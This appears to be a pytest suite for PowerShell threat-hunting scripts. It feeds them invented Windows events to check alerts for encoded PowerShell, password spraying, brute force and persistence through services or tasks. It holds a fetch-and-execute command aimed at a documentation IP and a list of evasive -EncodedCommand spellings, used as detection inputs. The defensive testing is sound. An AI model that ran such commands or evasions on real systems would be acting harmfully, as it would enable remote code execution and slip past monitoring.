"""The PowerShell hunts, run for real on invented events.

Needs PowerShell. Set TRIAGE_PWSH to choose which one (CI does: pwsh on Linux,
pwsh and powershell, version 5.1, on Windows) and a missing binary then fails
instead of skipping.
"""

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "samples"))

import make_windows_events as sample  # noqa: E402
from make_windows_events import encoded, event, logon, process, task  # noqa: E402

from triage.correlator import Correlator  # noqa: E402
from triage.parsers import load  # noqa: E402
from triage.scorer import score_all  # noqa: E402

HUNT = ROOT / "hunt"
PWSH = shutil.which(os.environ.get("TRIAGE_PWSH", "pwsh"))
needs_pwsh = pytest.mark.skipif(PWSH is None and "TRIAGE_PWSH" not in os.environ,
                                reason="PowerShell is not installed")

HOST = "srv-01"
CMD = r"C:\Windows\System32\cmd.exe"
DOWNLOAD = "Invoke-RestMethod http://203.0.113.50/a.txt | Invoke-Expression"
SYSMON = sample.SYSMON


def run_hunt(tmp_path, events, *options):
    source, out = tmp_path / "events.json", tmp_path / "alerts.json"
    source.write_text(json.dumps(events), encoding="utf-8")
    env = dict(os.environ, DOTNET_SYSTEM_GLOBALIZATION_INVARIANT="1")
    done = subprocess.run(
        [PWSH, "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", str(HUNT / "Invoke-WindowsHunt.ps1"),
         "-Path", str(source), "-OutFile", str(out), *options],
        capture_output=True, text=True, env=env, timeout=120)
    assert done.returncode == 0, done.stdout + done.stderr
    return json.loads(out.read_text(encoding="utf-8"))


def by_host(alerts):
    found = {}
    for a in alerts:
        found.setdefault(a["host"], []).append(a)
    return found


def test_the_scripts_are_ascii():
    # Windows PowerShell 5.1 reads a file without a BOM in the local code page.
    for script in HUNT.glob("*.ps1"):
        script.read_bytes().decode("ascii")


def test_the_sample_is_what_its_script_writes():
    assert (ROOT / "samples" / "windows.json").read_text(encoding="utf-8") == sample.render()


@needs_pwsh
def test_the_sample_becomes_one_critical_and_one_medium(tmp_path):
    alerts = run_hunt(tmp_path, sample.build())
    assert [(a["host"][:6], a["technique_id"], a["severity"]) for a in alerts] == [
        ("ws-14.", "T1059", "medium"),
        ("web-01", "T1110", "medium"),
        ("web-01", "T1078", "critical"),
        ("web-01", "T1059", "high"),
        ("web-01", "T1543", "high"),
        ("web-01", "T1070", "high"),
    ]
    incidents = Correlator(window_minutes=30).correlate(load(str(tmp_path / "alerts.json")))
    score_all(incidents)
    assert sorted((i.host, i.severity.name) for i in incidents) == [
        ("web-01.corp.example", "CRITICAL"), ("ws-14.corp.example", "MEDIUM")]


@needs_pwsh
def test_no_events_is_an_empty_list(tmp_path):
    assert run_hunt(tmp_path, []) == []


@needs_pwsh
def test_one_alert_is_still_a_list(tmp_path):
    alerts = run_hunt(tmp_path, [event(0, HOST, "Security", 1102, SubjectUserName="bob")])
    assert [(a["technique_id"], a["raw"]) for a in alerts] == [("T1070", "account: bob")]


# --- encoded commands ------------------------------------------------------

SPELLINGS = {
    "full": "powershell.exe -EncodedCommand {}",
    "short": "powershell.exe -e {}",
    "ec": "powershell.exe -ec {}",
    "case": "powershell.exe -NoP -eNcOdEd {}",
    "slash": "powershell.exe /enc {}",
    "en-dash": "powershell.exe \u2013enc {}",
    "colon": "powershell.exe -enc:{}",
    "quoted": 'powershell.exe -enc "{}"',
    "renamed": r"C:\Users\Public\notes.exe -enc {}",
}


@needs_pwsh
def test_every_spelling_powershell_accepts_is_decoded(tmp_path):
    events = [process(i, name, line.format(encoded(DOWNLOAD)), CMD)
              for i, (name, line) in enumerate(SPELLINGS.items())]
    found = by_host(run_hunt(tmp_path, events))
    assert set(found) == set(SPELLINGS)
    for name, alerts in found.items():
        assert [a["severity"] for a in alerts] == ["high"], name
        assert DOWNLOAD in alerts[0]["raw"], name


@needs_pwsh
def test_what_is_not_an_encoded_command_stays_quiet(tmp_path):
    lines = {
        "plain": "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1",
        "other-flag": "tool.exe -key " + encoded(DOWNLOAD),
        "not-text": "tool.exe -enc " + "/" * 40,
        "policy": "powershell.exe -ExecutionPolicy Bypass -Command Get-Date",
        "odd-length": "tool.exe -e abcdefghijklmnopqrstuvwxyz",
    }
    events = [process(i, name, line, CMD) for i, (name, line) in enumerate(lines.items())]
    assert run_hunt(tmp_path, events) == []


@needs_pwsh
def test_the_severity_follows_the_text_and_the_parent(tmp_path):
    events = [
        process(0, "inventory", "powershell -enc " + encoded("Get-Service"), CMD),
        process(1, "download", "powershell -enc " + encoded(DOWNLOAD), CMD),
        process(2, "webserver", "powershell -enc " + encoded("whoami /all"), r"C:\Windows\System32\inetsrv\w3wp.exe"),
        process(3, "office", "powershell -enc " + encoded("whoami /all"), r"C:\Program Files\Office\WINWORD.EXE"),
        event(4, "sysmon", SYSMON, 1, CommandLine="powershell -enc " + encoded("whoami /all"),
              ParentImage=r"C:\inetpub\w3wp.exe"),
    ]
    assert {a["host"]: a["severity"] for a in run_hunt(tmp_path, events)} == {
        "inventory": "medium", "download": "high", "webserver": "critical", "office": "critical", "sysmon": "critical"}


@needs_pwsh
def test_one_process_logged_twice_is_one_alert(tmp_path):
    line = "powershell -enc " + encoded(DOWNLOAD)

    def sysmon(minutes, host):
        return event(minutes, host, SYSMON, 1, CommandLine=line, ParentImage=CMD)

    events = [
        process(0, "both-logs", line, CMD), sysmon(0.01, "both-logs"),
        process(0, "ran-twice", line, CMD), process(0.01, "ran-twice", line, CMD),
        process(0, "later", line, CMD), sysmon(5, "later"),
    ]
    found = by_host(run_hunt(tmp_path, events))
    assert {h: len(a) for h, a in found.items()} == {"both-logs": 1, "ran-twice": 2, "later": 2}


@needs_pwsh
def test_an_id_from_another_log_is_ignored(tmp_path):
    line = "powershell -enc " + encoded(DOWNLOAD)
    events = [event(0, HOST, "System", 1, CommandLine=line), event(1, HOST, "Application", 1102),
              event(2, HOST, "Application", 7045, ServiceName="x", ImagePath=r"C:\Users\Public\x.exe")]
    assert run_hunt(tmp_path, events) == []


# --- password attacks ------------------------------------------------------

def failures(host, users, ip="198.51.100.7", every=0.1, start=0.0):
    return [logon(start + i * every, host, u, ip, ok=False) for i, u in enumerate(users)]


@needs_pwsh
def test_spray_and_brute_force_thresholds(tmp_path):
    many = [f"user{i}" for i in range(8)]
    events = [
        *failures("spray", many),
        *failures("seven", many[:7]),
        *failures("brute", ["admin"] * 10),
        *failures("nine", ["admin"] * 9),
        *failures("slow", many, every=3),
        *failures("one-account-many-cases", ["Admin", "ADMIN"] * 4),
        *failures("local", ["admin"] * 20, ip="127.0.0.1"),
        *failures("no-address", ["admin"] * 20, ip="-"),
        *[e for i, u in enumerate(many) for e in failures("many-sources", [u], ip=f"198.51.100.{i}")],
    ]
    alerts = run_hunt(tmp_path, events)
    assert {a["host"]: a["signature"] for a in alerts} == {
        "spray": "Password spray", "brute": "Password brute force"}
    assert len(alerts) == 2
    assert {a["severity"] for a in alerts} == {"medium"}


@needs_pwsh
def test_a_long_attack_raises_one_alert_per_window(tmp_path):
    alerts = run_hunt(tmp_path, failures(HOST, ["admin"] * 250, every=0.1))   # 25 minutes
    assert len(alerts) == 3


@needs_pwsh
def test_success_after_the_attack(tmp_path):
    many = [f"user{i}" for i in range(8)]
    ip = "198.51.100.7"
    events = [
        *failures("cracked", many), logon(2, "cracked", "USER3", ip, ok=True), logon(3, "cracked", "user3", ip, ok=True),
        *failures("other-address", many), logon(2, "other-address", "user3", "10.0.0.4", ok=True),
        *failures("other-account", many), logon(2, "other-account", "helpdesk", ip, ok=True),
        *failures("too-late", many), logon(90, "too-late", "user3", ip, ok=True),
        *failures("typo", ["user3"] * 2), logon(2, "typo", "user3", ip, ok=True),
        # The spray goes on after the alert; the account that gives in came later.
        *failures("late-target", many + ["user8", "user9"]), logon(2, "late-target", "user9", ip, ok=True),
        *failures("ipv6-form", many, ip="::ffff:" + ip), logon(2, "ipv6-form", "user3", ip, ok=True),
    ]
    alerts = [a for a in run_hunt(tmp_path, events) if a["technique_id"] == "T1078"]
    assert sorted(a["host"] for a in alerts) == ["cracked", "ipv6-form", "late-target"]
    assert {(a["severity"], a["src_ip"]) for a in alerts} == {("critical", ip)}


# --- persistence -----------------------------------------------------------

@needs_pwsh
def test_services_and_tasks(tmp_path):
    services = {
        "svc-public": r"C:\Users\Public\helper.exe",
        "svc-programdata": r'"C:\ProgramData\helper.exe" -k',
        "svc-shell": r"%COMSPEC% /c start helper",
        "svc-script": r"C:\Windows\System32\rundll32.exe helper.dll,Run",
        "svc-encoded": "helper.exe -enc " + encoded("whoami /all"),
        "ok-vendor": r'"C:\Program Files\Example\agent.exe" --service',
        "ok-driver": r"\SystemRoot\System32\drivers\example.sys",
        "ok-defender": r'"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"',
        # Named like Defender's folder, but not in it.
        "svc-lookalike": r"C:\Users\Public\ProgramData\Microsoft\Windows Defender\helper.exe",
    }
    tasks = {
        "task-shell": ("powershell.exe", "-File C:\\scripts\\x.ps1"),
        "task-temp": (r"%TEMP%\x.exe", ""),
        "task-escaped": ("cmd.exe", "/c a &amp;&amp; b"),
        "ok-task": (r"C:\Program Files\Example\update.exe", "/silent"),
    }
    events = [event(i, h, "System", 7045, ServiceName="s", ImagePath=p) for i, (h, p) in enumerate(services.items())]
    events += [task(i, h, r"\t", c, a) for i, (h, (c, a)) in enumerate(tasks.items())]
    alerts = run_hunt(tmp_path, events)
    expected = {h: "T1543" if h.startswith("svc") else "T1053"
                for h in [*services, *tasks] if not h.startswith("ok-")}
    assert {a["host"]: a["technique_id"] for a in alerts} == expected
    assert "/c a && b" in next(a["raw"] for a in alerts if a["host"] == "task-escaped")


@needs_pwsh
def test_decoded_text_is_data(tmp_path):
    """The hunt never runs what it decodes, and a long command is cut."""
    trace = tmp_path / "ran.txt"
    text = f"Set-Content -Path '{trace}' -Value ran; " + "# pad " * 400
    alerts = run_hunt(tmp_path, [process(0, HOST, "powershell -enc " + encoded(text), CMD)])
    assert len(alerts) == 1 and len(alerts[0]["raw"]) <= 1003
    assert not trace.exists()
